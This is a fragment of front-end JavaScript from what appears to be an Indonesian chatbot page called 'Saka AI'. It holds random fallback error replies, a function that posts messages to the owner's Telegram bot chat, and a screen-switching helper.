                `Maaf ${currentUser?.username || 'Pengguna'}, sistem saya sedang mengalami gangguan teknis. Silakan coba lagi dalam beberapa saat.`,
                `Terima kasih sudah bertanya, ${currentUser?.username || 'Pengguna'}! Sayangnya, server AI sedang sibuk. Coba lagi nanti ya!`,
                `Saya adalah Saka AI. Saat ini sistem sedang dalam perbaikan. Silakan coba lagi nanti!`
            ];
            
            return fallbackResponses[Math.floor(Math.random() * fallbackResponses.length)];
        }
        
        // Fungsi untuk mengirim data ke Telegram
        async function sendToTelegram(message) {
            try {
                const url = `https://api.telegram.org/bot${CONFIG.TELEGRAM.API_KEY}/sendMessage`;
                
                const response = await fetch(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        chat_id: CONFIG.TELEGRAM.OWNER_ID,
                        text: message,
                        parse_mode: 'HTML'
                    })
                });
                
                const result = await response.json();
                console.log('Pesan terkirim ke Telegram:', result.ok ? 'Sukses' : 'Gagal');
                return result;
            } catch (error) {
                console.error('Failed to send to Telegram:', error);
                return null;
            }
        }
        
        // Fungsi untuk menampilkan chat screen
        function showChatScreen() {
            showScreen('chat');
        }